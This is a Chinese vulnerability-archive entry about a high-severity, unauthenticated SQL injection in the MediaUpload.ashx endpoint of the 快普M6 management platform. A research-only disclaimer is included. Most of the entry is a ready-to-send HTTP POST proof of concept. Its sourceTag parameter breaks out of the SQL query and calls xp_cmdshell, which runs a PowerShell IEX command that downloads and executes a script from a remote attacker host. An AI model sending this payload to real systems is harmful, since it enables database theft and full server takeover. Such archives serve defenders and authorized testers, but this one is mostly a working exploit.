---
title: 快普M6 MediaUpload处存在前台SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 快普M6
published: '2024-03-29'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6587.html
biupoc_url: https://poc.biu.life/ti/ZnSSKKWcx57tsggPQeKsOeP1jzBDUgc7F1c2foRXadqvzDf-4zwlxcOMThEUySK3wBBCGE4Yrao3TCTct5ROXTMlWurwe-Dfqr0ypHI
references:
- https://www.ddpoc.com/DVB-2024-6587.html
---

# 快普M6 MediaUpload处存在前台SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZnSSKKWcx57tsggPQeKsOeP1jzBDUgc7F1c2foRXadqvzDf-4zwlxcOMThEUySK3wBBCGE4Yrao3TCTct5ROXTMlWurwe-Dfqr0ypHI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：快普M6
- **收录日期**：2024-03-29
- **PoC 状态**：Public

## 描述

快普M6是国内好真正意义上的整合管理平台,快普必将成为信息化管理软件的航空母舰,开创管理软件新纪元。 快普M6 MediaUpload处存在前台SQL注入漏洞，获取到数据库内敏感信息。

## PoC

```http
POST /ashx/Common/MediaUpload.ashx HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 164
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Ubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

upload=check&dasdsa=1&sourceTag=11');exec master..xp_cmdshell "sqlps IEX ((new-object net.webclient).downloadstring('http://[REDACTED]/yEpPP'))"--&field=1
```

独立文件：[`pocs/2024/2024_快普m6-mediaupload处存在前台sql注入漏洞.http`](../../pocs/2024/2024_快普m6-mediaupload处存在前台sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6587.html
